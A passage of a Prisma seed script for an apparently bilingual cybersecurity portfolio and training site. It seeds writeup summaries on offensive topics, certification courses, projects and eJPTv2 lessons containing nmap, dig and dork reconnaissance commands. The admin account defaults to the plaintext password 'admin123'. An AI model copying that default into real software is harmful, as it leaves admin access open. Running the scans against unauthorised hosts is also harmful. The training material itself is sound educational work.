import { PrismaClient } from '@prisma/client'
import { SQLI_LESSON_MARKER, sqliLessonContent } from './sqli-lesson-content'
import {
  cptsAgreementsLessonContent,
  cptsInfoGatheringLessonContent,
} from './cpts-lessons-content'

const prisma = new PrismaClient()

async function main() {
  console.log('🌱 Smart seeding database (additive mode)...')

  // ============================================
  // WRITEUPS - check-first, skip if exists
  // ============================================
  const writeUps = [
    {
      title: 'OSINT & Passive Reconnaissance: Mapping a Target Without Touching It',
      titleAr: 'الاستطلاع السلبي وجمع المعلومات المفتوحة (OSINT): كيف تفهم الهدف قبل الفحص',
      description: 'A practical overview of Open Source Intelligence (OSINT) and passive reconnaissance techniques. Learn how security professionals combine Google Dorks, Shodan, Censys, Wayback Machine, WHOIS, DNS records, and tools like theHarvester and SpiderFoot to map an organization’s public footprint legally without sending a single intrusive packet.',
      descriptionAr: 'دليل عملي لأساسيات جمع المعلومات من المصادر المفتوحة (OSINT) والاستطلاع السلبي. تعرّف على كيف يجمع مختبرو الاختراق المؤشرات العامة عبر Google Dorks و Shodan و Wayback Machine و WHOIS وسجلات DNS وأدوات مثل theHarvester و SpiderFoot لبناء صورة أولية عن الهدف بشكل قانوني ودون إرسال حزم فحص مباشرة.',
      type: 'ARTICLE',
      date: '2026-12-29',
      tags: 'osint,reconnaissance,shodan,dns,google-dorks,passive-recon',
      category: 'OFFENSIVE',
      featured: true,
      imageUrl: null,
      order: 0,
    },
    {
      title: 'Phishing Attacks Explained: Detecting & Defending Against Social Engineering',
      titleAr: 'التصيد الإلكتروني (Phishing): كيف تكتشف الهجمات وتحمي نفسك ومؤسستك',
      description: 'Understand the most common phishing vectors including spear phishing, credential harvesting, lookalike domains, and malicious attachments. Includes a practical checklist for inspecting email headers, verifying links safely, and strengthening defenses with MFA, SPF, DKIM, and DMARC policies.',
      descriptionAr: 'تعرّف على أشهر أساليب التصيد الإلكتروني مثل التصيد الموجه (Spear Phishing)، وسرقة بيانات الدخول، والنطاقات المشابهة، والمرفقات الضارة. يتضمن المقال قائمة تحقق عملية لفحص رؤوس الرسائل (Headers) والتحقق من الروابط بأمان، وطرق تعزيز الحماية باستخدام MFA وسياسات SPF و DKIM و DMARC.',
      type: 'TUTORIAL',
      date: '2026-12-29',
      tags: 'phishing,social-engineering,email-security,spf,dkim,dmarc,awareness',
      category: 'DEFENSIVE',
      featured: true,
      imageUrl: null,
      order: 0,
    },
    {
      title: 'Kerberoasting Attack: Extracting Service Account Hashes from Active Directory',
      titleAr: 'هجوم كيربيرواستينغ: استخراج تجزئات حسابات الخدمة من Active Directory',
      description: 'A deep dive into Kerberoasting, an attack technique that exploits Kerberos TGS tickets to extract service account password hashes. This guide covers the theory behind Kerberos authentication, identifying vulnerable service accounts, requesting TGS tickets using tools like Rubeus and GetUserSPNs.py, and cracking the hashes offline using Hashcat. Includes detection strategies and mitigation techniques for defenders.',
      descriptionAr: 'دليل متعمق حول هجوم كيربيرواستينغ، وهو تقنية هجوم تستغل تذاكر Kerberos TGS لاستخراج تجزئات كلمات مرور حسابات الخدمة. يغطي هذا الدليل النظرية وراء مصادقة Kerberos، وتحديد حسابات الخدمة الضعيفة، وطلب تذاكر TGS باستخدام أدوات مثل Rubeus و GetUserSPNs.py، وتكسير التجزئات خارجياً باستخدام Hashcat.',
      type: 'ARTICLE',
      date: '2024-11-15',
      tags: 'active-directory,kerberos,kerberoasting,red-team,offensive-security',
      category: 'OFFENSIVE',
      featured: true,
      imageUrl: null,
      order: 1,
    },
    {
      title: 'AS-REP Roasting: Exploiting Kerberos Pre-Authentication',
      titleAr: 'هجوم AS-REP Roasting: استغلال المصادقة المسبقة لـ Kerberos',
      description: 'Comprehensive guide on AS-REP Roasting, targeting accounts with DONT_REQUIRE_PREAUTH flag set in Active Directory. Learn how to identify vulnerable accounts using LDAP queries, request AS-REP messages, and crack the resulting hashes. This article covers the full attack lifecycle from reconnaissance to credential access.',
      descriptionAr: 'دليل شامل حول هجوم AS-REP Roasting، الذي يستهدف الحسابات التي تم تعيين علامة DONT_REQUIRE_PREAUTH فيها في Active Directory. تعرف على كيفية تحديد الحسابات الضعيفة باستخدام استعلامات LDAP، وطلب رسائل AS-REP، وتكسير التجزئات الناتجة.',
      type: 'ARTICLE',
      date: '2024-10-28',
      tags: 'active-directory,kerberos,as-rep-roasting,credential-access,red-team',
      category: 'OFFENSIVE',
      featured: true,
      imageUrl: null,
      order: 2,
    },
    {
      title: 'Windows Privilege Escalation: From Low-Priv Shell to SYSTEM',
      titleAr: 'تصعيد الصلاحيات في ويندوز: من صلاحيات منخفضة إلى SYSTEM',
      description: 'A complete walkthrough of Windows privilege escalation techniques. Covers service misconfigurations, unquoted service paths, DLL hijacking, token impersonation, registry exploits, stored credentials, and always-install-elevated. Includes automated enumeration with WinPEAS and manual techniques for CTFs and real engagements.',
      descriptionAr: 'دليل كامل لتقنيات تصعيد الصلاحيات في ويندوز. يغطي إعدادات الخدمة الخاطئة، ومسارات الخدمة غير المقتبسة، واختطاف DLL، وانتحال الرموز، واستغلال السجل، وبيانات الاعتماد المخزنة، والتثبيت الدائم بمرتفعة.',
      type: 'TUTORIAL',
      date: '2024-09-10',
      tags: 'windows,privilege-escalation,enumeration,post-exploitation,ctf',
      category: 'OFFENSIVE',
      featured: false,
      imageUrl: null,
      order: 3,
    },
    {
      title: 'Linux Privilege Escalation: A Comprehensive Cheat Sheet',
      titleAr: 'تصعيد الصلاحيات في لينكس: ورقة غش شاملة',
      description: 'Master Linux privilege escalation with this comprehensive guide covering SUID binaries, sudo misconfigurations, cron jobs, capabilities, NFS no_root_squash, kernel exploits, and path hijacking. Learn systematic enumeration with LinPEAS and manual checks to find your way to root.',
      descriptionAr: 'أتقن تصعيد الصلاحيات في لينكس مع هذا الدليل الشامل الذي يغطي ملفات SUID الثنائية، وإعدادات sudo الخاطئة، ومهام cron، والقدرات، و NFS no_root_squash، واستغلالات النواة، واختطاف المسارات.',
      type: 'TUTORIAL',
      date: '2024-08-22',
      tags: 'linux,privilege-escalation,suid,sudo,kernel-exploit,ctf',
      category: 'OFFENSIVE',
      featured: false,
      imageUrl: null,
      order: 4,
    },
    {
      title: 'Web Application Penetration Testing Methodology',
      titleAr: 'منهجية اختبار اختراق تطبيقات الويب',
      description: 'A structured methodology for web application penetration testing following OWASP Top 10. Covers reconnaissance, mapping, vulnerability scanning, manual testing for XSS, SQLi, SSRF, IDOR, authentication flaws, and business logic vulnerabilities. Includes real-world examples and reporting templates.',
      descriptionAr: 'منهجية منظمة لاختبار اختراق تطبيقات الويب وفقاً لـ OWASP Top 10. يغطي الاستطلاع، والتعيين، ومسح الثغرات، والاختبار اليدوي لـ XSS و SQLi و SSRF و IDOR وتثقبت المصادقة وثغرات منطق الأعمال.',
      type: 'ARTICLE',
      date: '2024-07-15',
      tags: 'web-security,owasp,xss,sqli,penetration-testing,bug-bounty',
      category: 'WEB',
      featured: true,
      imageUrl: null,
      order: 5,
    },
    {
      title: 'Network Reconnaissance with Nmap: From Basics to Advanced',
      titleAr: 'الاستطلاع الشبكي باستخدام Nmap: من الأساسيات إلى المتقدمة',
      description: 'Master Nmap for network reconnaissance and vulnerability discovery. This guide covers host discovery, port scanning techniques (SYN, UDP, ACK), service and version detection, OS fingerprinting, NSE scripts, timing templates, and evasion techniques. Includes practical examples for CTFs and professional engagements.',
      descriptionAr: 'أتقن Nmap للاستطلاع الشبكي واكتشاف الثغرات. يغطي هذا الدليل اكتشاف المضيفين، وتقنيات مسح المنافذ (SYN و UDP و ACK)، واكتشاف الخدمات والإصدارات، وبصمات نظام التشغيل، وسكربتات NSE، وقوالب التوقيت، وتقنيات التهرب.',
      type: 'VIDEO',
      date: '2024-06-20',
      tags: 'nmap,network-scanning,reconnaissance,enumeration,penetration-testing',
      category: 'NETWORK',
      featured: false,
      imageUrl: null,
      order: 6,
    },
    {
      title: 'Reverse Shells: A Complete Guide for Penetration Testers',
      titleAr: 'الأصداف العكسية: دليل كامل لمختبري الاختراق',
      description: 'Everything you need to know about reverse shells. Covers netcat, bash, Python, PHP, PowerShell reverse shells, shell upgrading with Python pty and stty, common ports and evasion techniques. Includes a quick reference cheat sheet for generating shells on the fly during engagements.',
      descriptionAr: 'كل ما تحتاج معرفته عن الأصداف العكسية. يغطي أصداف netcat و bash و Python و PHP و PowerShell، وترقية الأصداف باستخدام Python pty و stty، والمنافذ الشائعة وتقنيات التهرب.',
      type: 'TUTORIAL',
      date: '2024-05-10',
      tags: 'reverse-shell,netcat,pentesting,post-exploitation,cheatsheet',
      category: 'MISC',
      featured: false,
      imageUrl: null,
      order: 7,
    },
    {
      title: 'SQL Injection Techniques: Union, Blind, and Out-of-Band',
      titleAr: 'تقنيات حقن SQL: الاتحاد، الأعمى، وخارج النطاق',
      description: 'Deep dive into SQL injection attacks covering error-based, union-based, boolean-based blind, time-based blind, and out-of-band SQLi. Learn WAF bypass techniques, second-order injection, and database-specific payloads for MySQL, PostgreSQL, MSSQL, and Oracle. Includes automated tooling with sqlmap.',
      descriptionAr: 'غوص عميق في هجمات حقن SQL يغطي الأخطاء، والاتحاد، والأعمى المنطقي، والأعمى الزمني، وحقن SQL خارج النطاق. تعرف على تقنيات تجاوز WAF، والحقن من الدرجة الثانية.',
      type: 'ARTICLE',
      date: '2024-04-05',
      tags: 'sql-injection,web-security,waf-bypass,sqlmap,owasp',
      category: 'WEB',
      featured: false,
      imageUrl: null,
      order: 8,
    },
  ]

  console.log('📝 Checking writeups...')
  let writeupsCreated = 0
  for (const wu of writeUps) {
    const existing = await prisma.writeUp.findFirst({ where: { title: wu.title } })
    if (!existing) {
      await prisma.writeUp.create({ data: wu })
      writeupsCreated++
    }
  }
  console.log(`  - ${writeupsCreated} writeups created, ${writeUps.length - writeupsCreated} skipped (already exist)`)

  // ============================================
  // COURSES - check-first, skip if exists
  // ============================================
  const courses = [
    {
      title: 'eJPTv2 - eLearnSecurity Junior Penetration Tester',
      titleAr: 'eJPTv2 - مختبر الاختراق المبتدئ من eLearnSecurity',
      description: 'Excellent beginner-to-intermediate certification covering network scanning, web application testing, system hacking, and penetration testing methodologies. Features hands-on labs in a realistic environment. Great starting point for aspiring penetration testers.',
      descriptionAr: 'شهادة ممتازة من المبتدئ إلى المتوسط تغطي مسح الشبكات، واختبار تطبيقات الويب، واختراق الأنظمة، ومنهجيات اختبار الاختراق. تتميز بمختبرات عملية في بيئة واقعية. نقطة انطلاق رائعة لمختبري الاختراق الطموحين.',
      price: 'PAID',
      presenter: 'INE Security',
      company: 'INE Security',
      rating: 4.7,
      students: 15000,
      certName: 'eJPTv2',
      tags: 'penetration-testing,network-security,beginner,hands-on',
      order: 1,
    },
    {
      title: 'CPTS - Certified Penetration Testing Specialist',
      titleAr: 'CPTS - أخصائي اختبار الاختراق المعتمد',
      description: 'Advanced penetration testing certification by HackTheBox covering Active Directory attacks, web exploitation, privilege escalation, and red teaming methodologies. Requires strong practical skills with challenging proctored exam. One of the most respected practical certs in the industry.',
      descriptionAr: 'شهادة اختبار اختراق متقدمة من HackTheBox تغطي هجمات Active Directory، واستغلال الويب، وتصعيد الصلاحيات، ومنهجيات الفرق الحمراء. تتطلب مهارات عملية قوية مع امتحان مراقب صعب.',
      price: 'PAID',
      presenter: 'HackTheBox Academy',
      company: 'HackTheBox',
      rating: 4.8,
      students: 8500,
      certName: 'CPTS',
      tags: 'penetration-testing,red-team,active-directory,advanced',
      order: 2,
    },
    {
      title: 'PNPT - Practical Network Penetration Tester',
      titleAr: 'PNPT - مختبر اختراق الشبكات العملي',
      description: 'Hands-on network penetration testing certification by TCM Security. Features a real-world-like engagement where you attack a simulated corporate network. Covers initial access, lateral movement, privilege escalation, and reporting. Excellent practical certification.',
      descriptionAr: 'شهادة اختبار اختراق الشبكات العملية من TCM Security. تتميز بمشاركة واقعية حيث تهاجم شبكة مؤسسية محاكاة. تغطي الوصول الأولي، والحركة الجانبية، وتصعيد الصلاحيات، والتقارير.',
      price: 'PAID',
      presenter: 'TCM Security',
      company: 'TCM Security',
      rating: 4.6,
      students: 6200,
      certName: 'PNPT',
      tags: 'network-security,penetration-testing,practical,engagement',
      order: 3,
    },
    {
      title: 'CRTP - Certified Red Team Professional',
      titleAr: 'CRTP - محترف الفريق الأحمر المعتمد',
      description: 'Specialized certification focused on Active Directory attacks and red teaming by Altered Security. Deep dive into Kerberos attacks, domain dominance, lateral movement techniques, and AD security assessment. Essential for red teamers and AD security professionals.',
      descriptionAr: 'شهادة متخصصة تركز على هجمات Active Directory والفرق الحمراء من Altered Security. غوص عميق في هجمات Kerberos، وهيمنة النطاق، وتقنيات الحركة الجانبية، وتقييم أمان AD.',
      price: 'PAID',
      presenter: 'Altered Security',
      company: 'Altered Security',
      rating: 4.7,
      students: 4800,
      certName: 'CRTP',
      tags: 'red-team,active-directory,kerberos,domain-attacks',
      order: 4,
    },
    {
      title: 'CEH - Certified Ethical Hacker',
      titleAr: 'CEH - الهاكر الأخلاقي المعتمد',
      description: 'Foundational ethical hacking certification by EC-Council covering a broad range of topics including reconnaissance, system hacking, malware, social engineering, web app hacking, and cloud computing. Good for building a theoretical foundation and meeting compliance requirements.',
      descriptionAr: 'شهادة الهاكر الأخلاقي الأساسية من EC-Council تغطي مجموعة واسعة من المواضيع بما في ذلك الاستطلاع، واختراق الأنظمة، والبرمجيات الخبيثة، والهندسة الاجتماعية، واختراق تطبيقات الويب.',
      price: 'PAID',
      presenter: 'EC-Council',
      company: 'EC-Council',
      rating: 4.3,
      students: 85000,
      certName: 'CEH',
      tags: 'ethical-hacking,foundation,compliance,theory',
      order: 5,
    },
    {
      title: 'OSCP - Offensive Security Certified Professional',
      titleAr: 'OSCP - محترف الأمن الهجومي المعتمد',
      description: 'The gold standard in offensive security certifications. A grueling 24-hour hands-on exam requiring you to compromise multiple machines in a lab environment. Covers buffer overflows, privilege escalation, pivoting, and web application attacks. Respected by employers worldwide.',
      descriptionAr: 'المعيار الذهبي في شهادات الأمن الهجومي. امتحان عملي شامل مدته 24 ساعة يتطلب اختراق أجهزة متعددة في بيئة مختبر. يغطي تجاوز سعة المخزن المؤقت، وتصعيد الصلاحيات، والتمرير، وهجمات تطبيقات الويب.',
      price: 'PAID',
      presenter: 'Offensive Security',
      company: 'Offensive Security',
      rating: 4.9,
      students: 32000,
      certName: 'OSCP',
      tags: 'offensive-security,oscp,hands-on,gold-standard,exam',
      order: 6,
    },
    {
      title: 'CompTIA Security+ - Security Fundamentals',
      titleAr: 'CompTIA Security+ - أساسيات الأمن',
      description: 'Vendor-neutral foundational security certification covering threats, attacks, risk management, cryptography, identity management, and security architecture. Excellent starting point for IT professionals transitioning to cybersecurity. Widely recognized and DoD 8570 compliant.',
      descriptionAr: 'شهادة أمن أساسية محايدة للموردين تغطي التهديدات والهجمات وإدارة المخاطر والتشفير وإدارة الهوية وهندسة الأمان. نقطة انطلاق ممتازة لمحترفي تقنية المعلومات الانتقال إلى الأمن السيبراني.',
      price: 'PAID',
      presenter: 'CompTIA',
      company: 'CompTIA',
      rating: 4.5,
      students: 120000,
      certName: 'CompTIA Security+',
      tags: 'security-fundamentals,comptia,compliance,beginner,dod-8570',
      order: 7,
    },
    {
      title: 'Introduction to Networks',
      titleAr: 'مقدمة في الشبكات',
      description: 'A foundational course covering core networking concepts, network types and devices, IP & MAC addressing, the OSI model, and essential diagnostic commands for beginners in cybersecurity.',
      descriptionAr: 'كورس تأسيسي يشرح أساسيات شبكات الحاسوب، أنواع الشبكات وأجهزتها، عناوين IP و MAC، نموذج OSI، وأهم أوامر فحص الشبكة للمبتدئين في الأمن السيبراني.',
      price: 'FREE',
      presenter: 'Kunntc Academy',
      company: 'Kunntc Academy',
      rating: 4.9,
      students: 0,
      certName: 'Networking Basics',
      tags: 'networking,osi-model,tcp-ip,ip-addressing,beginner',
      order: 8,
    },
  ]

  console.log('📝 Checking courses...')
  let coursesCreated = 0
  for (const c of courses) {
    const existing = await prisma.course.findFirst({ where: { title: c.title } })
    if (!existing) {
      await prisma.course.create({ data: c })
      coursesCreated++
    }
  }
  console.log(`  - ${coursesCreated} courses created, ${courses.length - coursesCreated} skipped (already exist)`)

  // ============================================
  // CERTIFICATIONS - check-first, skip if exists
  // ============================================
  const certifications = [
    {
      title: 'eJPTv2 - eLearnSecurity Junior Penetration Tester',
      titleAr: 'eJPTv2 - مختبر الاختراق المبتدئ من eLearnSecurity',
      issuer: 'INE Security',
      date: '2024-03-15',
      imageUrl: null,
      verifyUrl: null,
      order: 1,
    },
    {
      title: 'CPTS - Certified Penetration Testing Specialist',
      titleAr: 'CPTS - أخصائي اختبار الاختراق المعتمد',
      issuer: 'HackTheBox',
      date: '2024-06-20',
      imageUrl: null,
      verifyUrl: null,
      order: 2,
    },
    {
      title: 'CompTIA Security+',
      titleAr: 'CompTIA Security+',
      issuer: 'CompTIA',
      date: '2023-11-10',
      imageUrl: null,
      verifyUrl: null,
      order: 3,
    },
    {
      title: 'CEH - Certified Ethical Hacker',
      titleAr: 'CEH - الهاكر الأخلاقي المعتمد',
      issuer: 'EC-Council',
      date: '2024-01-25',
      imageUrl: null,
      verifyUrl: null,
      order: 4,
    },
  ]

  console.log('📝 Checking certifications...')
  let certsCreated = 0
  for (const cert of certifications) {
    const existing = await prisma.certification.findFirst({ where: { title: cert.title } })
    if (!existing) {
      await prisma.certification.create({ data: cert })
      certsCreated++
    }
  }
  console.log(`  - ${certsCreated} certifications created, ${certifications.length - certsCreated} skipped (already exist)`)

  // ============================================
  // PROJECTS - check-first, skip if exists
  // ============================================
  const projects = [
    {
      title: 'Custom Nmap Scanner Tool',
      titleAr: 'أداة فحص Nmap مخصصة',
      description: 'A Python-based network scanner built on top of python-nmap library with enhanced features including automated service enumeration, vulnerability detection via NSE scripts, CSV/HTML report generation, and concurrent scanning. Features a CLI interface and web dashboard for managing scan targets and reviewing results.',
      descriptionAr: 'ماسح شبكات مبني على Python باستخدام مكتبة python-nmap مع ميزات محسنة تشمل التعداد التلقائي للخدمات، واكتشاف الثغرات عبر سكربتات NSE، وتوليد تقارير CSV/HTML، والمسح المتزامن. يتميز بواجهة سطر أوامر ولوحة تحكم ويب.',
      link: null,
      date: '2024-10-01',
      tags: 'python,nmap,network-scanning,automation,security-tool',
      order: 1,
    },
    {
      title: 'AD Attack Automation Script',
      titleAr: 'سكربت أتمتة هجمات Active Directory',
      description: 'Comprehensive PowerShell and Python toolkit for automating Active Directory attacks during red team engagements. Includes modules for Kerberoasting, AS-REP Roasting, DCSync, ACL enumeration, BloodHound data collection, and lateral movement. Features automated reporting and evidence collection for professional engagements.',
      descriptionAr: 'مجموعة أدوات شاملة من PowerShell و Python لأتمتة هجمات Active Directory أثناء عمليات الفريق الأحمر. تتضمن وحدات لـ Kerberoasting و AS-REP Roasting و DCSync و تعداد ACL وجمع بيانات BloodHound والحركة الجانبية.',
      link: null,
      date: '2024-08-15',
      tags: 'active-directory,red-team,powershell,python,automation',
      order: 2,
    },
    {
      title: 'Vulnerability Scanner',
      titleAr: 'ماسح الثغرات',
      description: 'A web application vulnerability scanner that detects common security flaws including XSS, SQLi, CSRF, and misconfigurations. Built with Python using asynchronous requests for fast scanning. Generates detailed reports with severity ratings, remediation steps, and proof-of-concept exploits.',
      descriptionAr: 'ماسح ثغرات تطبيقات الويب يكتشف عيوب الأمن الشائعة بما في ذلك XSS و SQLi و CSRF والإعدادات الخاطئة. مبني بـ Python باستخدام طلبات غير متزامنة للمسح السريع. يولد تقارير مفصلة مع تقييمات الخطورة.',
      link: null,
      date: '2024-06-10',
      tags: 'web-security,vulnerability-scanner,python,async,automation',
      order: 3,
    },
    {
      title: 'CTF Challenge Platform',
      titleAr: 'منصة تحديات CTF',
      description: 'A full-stack Capture The Flag platform for hosting cybersecurity challenges. Supports multiple challenge categories including web exploitation, cryptography, reverse engineering, forensics, and binary exploitation. Features user authentication, scoring system, hints, write-up submissions, and a real-time leaderboard. Built with Next.js and PostgreSQL.',
      descriptionAr: 'منصة Capture The Flag كاملة لاستضافة تحديات الأمن السيبراني. تدعم فئات تحديات متعددة بما في ذلك استغلال الويب والتشفير والهندسة العكسية والتحقيق الجنائي الرقمي واستغلال الملفات الثنائية.',
      link: null,
      date: '2024-04-20',
      tags: 'ctf,platform,nextjs,fullstack,cybersecurity,gamification',
      order: 4,
    },
    {
      title: 'Phishing Simulation Tool',
      titleAr: 'أداة محاكاة التصيد الإلكتروني',
      description: 'An enterprise phishing simulation and awareness training tool. Allows security teams to create custom phishing campaigns, track click rates, credential submissions, and training completion. Includes pre-built templates mimicking common attack vectors, a campaign dashboard with real-time analytics, and automated follow-up training for employees who fall for simulated attacks.',
      descriptionAr: 'أداة محاكاة التصيد الإلكتروني وتدريب الوعي للمؤسسات. تسمح لفرق الأمن بإنشاء حملات تصيد مخصصة، وتتبع معدلات النقر، وإرسال بيانات الاعتماد، وإكمال التدريب.',
      link: null,
      date: '2024-02-28',
      tags: 'phishing,social-engineering,security-awareness,enterprise,training',
      order: 5,
    },
    {
      title: 'Network Traffic Analyzer',
      titleAr: 'محلل حركة الشبكة',
      description: 'A real-time network traffic analysis tool built with Python and Scapy for capturing, parsing, and analyzing network packets. Features protocol detection, DNS query logging, HTTP request/response inspection, connection tracking, and anomaly detection. Includes a web-based dashboard for visualizing traffic patterns and generating security reports.',
      descriptionAr: 'أداة تحليل حركة الشبكة في الوقت الفعلي مبنية بـ Python و Scapy لالتقاط وتحليل حزم الشبكة. تتميز باكتشاف البروتوكول وتسجيل استعلامات DNS وفحص طلبات/استجابات HTTP وتتبع الاتصالات واكتشاف الشذوذ.',
      link: null,
      date: '2024-01-15',
      tags: 'network-security,packet-analysis,python,scapy,monitoring',
      order: 6,
    },
  ]

  console.log('📝 Checking projects...')
  let projectsCreated = 0
  for (const p of projects) {
    const existing = await prisma.project.findFirst({ where: { title: p.title } })
    if (!existing) {
      await prisma.project.create({ data: p })
      projectsCreated++
    }
  }
  console.log(`  - ${projectsCreated} projects created, ${projects.length - projectsCreated} skipped (already exist)`)

  // ============================================
  // ADMIN USER - only create if none exists
  // ============================================
  console.log('📝 Checking admin user...')
  const existingAdmin = await prisma.admin.findFirst()
  if (!existingAdmin) {
    const adminUsername = process.env.ADMIN_USERNAME || 'admin'
    const adminPassword = process.env.ADMIN_PASSWORD || 'admin123'
    await prisma.admin.create({
      data: {
        username: adminUsername,
        password: adminPassword,
      },
    })
    console.log(`  - Admin user created (${adminUsername})`)
  } else {
    console.log('  - Admin user already exists, skipped')
  }

  // ============================================
  // COURSE MODULES, LESSONS, CONTENT (eJPTv2)
  // Only create if the course was JUST created (not already existed)
  // ============================================
  console.log('📝 Checking eJPTv2 course structure...')
  const ejptCourse = await prisma.course.findFirst({ where: { title: { contains: 'eJPTv2' } } })

  if (ejptCourse) {
    // Check if eJPTv2 already has modules
    const existingModules = await prisma.courseModule.findMany({ where: { courseId: ejptCourse.id } })

    if (existingModules.length === 0) {
      // Only create modules if none exist for this course
      const ejptModules = [
        {
          courseId: ejptCourse.id,
          title: 'EJPTv2 Structure & Overview',
          titleAr: 'هيكل ومنظور eJPTv2',
          description: 'Understanding the exam structure, format, and what to expect',
          descriptionAr: 'فهم هيكل الامتحان والتنسيق وما يمكن توقعه',
          order: 0,
          lessons: [
            {
              title: 'Course Content Structure for eJPTv2',
              titleAr: 'هيكل محتوى الكورس لـ eJPTv2',
              description: 'Overview of all modules and lessons in the eJPTv2 course',
              descriptionAr: 'نظرة عامة على جميع الوحدات والدروس في كورس eJPTv2',
              duration: '1:59',
              order: 0,
              content: [
                { type: 'info', content: 'هذا الدرس هو نظرة عامة على هيكل الكورس بالكامل. ستجد هنا قائمة بجميع الوحدات والدروس التي سيتم تغطيتها خلال رحلتك في الحصول على شهادة eJPTv2.', order: 0 },
                { type: 'heading', heading: 'H2', content: 'منهجيات التقييم (Assessment Methodologies)', order: 1 },
                { type: 'quote', content: 'منهجية التقييم هي المنهج المنظم الذي يتبعه مختبر الاختراق لتقييم أمان النظام. تشمل التخطيط والاكتشاف والاستغلال والتقارير.', order: 2 },
                { type: 'text', content: 'The eJPTv2 examination focuses on practical penetration testing skills. You will be tested on your ability to identify vulnerabilities, exploit them, and document your findings in a professional manner.', order: 3 },
                { type: 'heading', heading: 'H3', content: 'Key Exam Topics', order: 4 },
                { type: 'text', content: 'The exam covers the following major domains that you need to master before attempting the certification:', order: 5 },
                { type: 'code', code: '1. Information Gathering & Reconnaissance\n2. Footprinting & Scanning\n3. Enumeration\n4. Vulnerability Assessment\n5. Web Application Attacks\n6. System Hacking\n7. Network Attacks\n8. Report Writing', language: 'bash', order: 6 },
                { type: 'link', linkUrl: 'https://security.ine.com', linkText: 'Visit INE Security for official exam details', order: 7 },
              ],
            },
            {
              title: 'Welcome & Getting Started',
              titleAr: 'مرحباً وابدأ هنا',
              description: 'Introduction to the course and lab environment setup',
              descriptionAr: 'مقدمة للكورس وإعداد بيئة المختبر',
              duration: '5:30',
              order: 1,
              content: [
                { type: 'text', content: 'Welcome to the eJPTv2 preparation course! This course is designed to take you from a beginner level to being ready to pass the eJPTv2 certification exam.', order: 0 },
                { type: 'heading', heading: 'H2', content: 'Lab Environment Setup', order: 1 },
                { type: 'text', content: 'Before we begin, you need to set up your lab environment. The eJPTv2 exam provides you with a dedicated lab that includes multiple vulnerable machines.', order: 2 },
                { type: 'code', code: '# Update your Kali Linux\nsudo apt update && sudo apt upgrade -y\n\n# Install essential tools\nsudo apt install -y nmap nikto gobuster dirb sqlmap\n\n# Verify installations\nnmap --version\ngobuster version', language: 'bash', order: 3 },
                { type: 'info', content: 'Make sure you have at least 8GB RAM and 50GB disk space for the lab VMs. VirtualBox or VMware Workstation are recommended.', order: 4 },
              ],
            },
            {
              title: 'Exam Format & Tips',
              titleAr: 'تنسيق الامتحان ونصائح',
              description: 'Understanding the exam format and strategies for success',
              descriptionAr: 'فهم تنسيق الامتحان واستراتيجيات النجاح',
              duration: '8:45',
              order: 2,
              content: [
                { type: 'heading', heading: 'H2', content: 'Exam Format', order: 0 },
                { type: 'text', content: 'The eJPTv2 exam is a practical, hands-on examination. You will be given access to a lab environment with multiple machines that have vulnerabilities.', order: 1 },
                { type: 'heading', heading: 'H3', content: 'Key Details', order: 2 },
                { type: 'text', content: 'Duration: 72 hours (3 days) from the time you start the exam. You can start and stop as you wish within this window. The exam consists of multiple machines with varying difficulty levels.', order: 3 },
                { type: 'quote', content: 'The most important skill is not knowing every tool, but knowing how to approach a new machine systematically. Follow a methodology and document everything.', order: 4 },
                { type: 'heading', heading: 'H3', content: 'Pro Tips', order: 5 },
                { type: 'text', content: 'Always start with a full port scan using Nmap. Document every finding as you go. Use the right tool for the right job. Practice time management.', order: 6 },
              ],
            },
          ],
        },
        {
          courseId: ejptCourse.id,
          title: 'Information Gathering',
          titleAr: 'جمع المعلومات',
          description: 'Passive and active reconnaissance techniques',
          descriptionAr: 'تقنيات الاستطلاع السلبي والنشط',
          order: 1,
          lessons: [
            {
              title: 'Passive Reconnaissance with OSINT',
              titleAr: 'الاستطلاع السلبي باستخدام OSINT',
              description: 'Gathering information without directly interacting with the target',
              descriptionAr: 'جمع المعلومات دون التفاعل المباشر مع الهدف',
              duration: '12:30',
              order: 0,
              content: [
                { type: 'heading', heading: 'H2', content: 'What is OSINT?', order: 0 },
                { type: 'text', content: 'Open Source Intelligence (OSINT) is the process of collecting information from publicly available sources to build a profile of your target.', order: 1 },
                { type: 'heading', heading: 'H3', content: 'Key OSINT Sources', order: 2 },
                { type: 'text', content: 'The following are essential sources for passive information gathering during a penetration testing engagement:', order: 3 },
                { type: 'code', code: '# DNS Information\ndig example.com ANY\nwhois example.com\n\n# Search Engine Dorks\nsite:example.com intitle:"index of"\nsite:example.com filetype:pdf\n\n# Subdomain Enumeration (passive)\ncurl -s "https://crt.sh/?q=%25.example.com&output=json" | jq .', language: 'bash', order: 4 },
                { type: 'link', linkUrl: 'https://www.shodan.io', linkText: 'Shodan - Internet-wide scanner for finding exposed devices', order: 5 },
                { type: 'info', content: 'Always document your findings with screenshots and timestamps. OSINT findings can reveal subdomains, technologies, and potential entry points.', order: 6 },
              ],
            },
            {
              title: 'Active Scanning with Nmap',
              titleAr: 'المسح النشط باستخدام Nmap',
              description: 'Network scanning and port discovery techniques',
              descriptionAr: 'تقنيات مسح الشبكة واكتشاف المنافذ',
              duration: '18:00',
              order: 1,
              content: [
                { type: 'heading', heading: 'H2', content: 'Nmap Fundamentals', order: 0 },
                { type: 'text', content: 'Nmap (Network Mapper) is the most important tool in a penetration tester toolkit. It is used for network discovery, port scanning, service/version detection, and OS fingerprinting.', order: 1 },
                { type: 'heading', heading: 'H3', content: 'Essential Nmap Scan Types', order: 2 },
                { type: 'code', code: '# SYN Scan (stealthy, default)\nnmap -sS -p- -T4 192.168.1.0/24\n\n# Service and version detection\nnmap -sV -sC -p- 192.168.1.100\n\n# UDP Scan (slow but finds DNS, SNMP)\nnmap -sU --top-ports 100 192.168.1.100\n\n# Comprehensive scan for CTF/Exam\nnmap -sS -sV -sC -O -A -p- -T4 192.168.1.100 -oN scan_results.txt\n\n# Script scanning for specific vulnerabilities\nnmap --script vuln 192.168.1.100', language: 'bash', order: 3 },
                { type: 'quote', content: 'A thorough Nmap scan at the beginning of your engagement sets the foundation for everything that follows. Never skip this step.', order: 4 },
              ],
            },
            {
              title: 'Web Application Discovery',
              titleAr: 'اكتشاف تطبيقات الويب',
              description: 'Directory enumeration and web technology fingerprinting',
              descriptionAr: 'تعداد الدلائل وبصمات تقنيات الويب',
              duration: '15:20',
              order: 2,
              content: [
                { type: 'heading', heading: 'H2', content: 'Directory & File Discovery', order: 0 },
                { type: 'text', content: 'Once you identify a web server running on port 80 or 443, the next step is to discover hidden directories, files, and endpoints.', order: 1 },
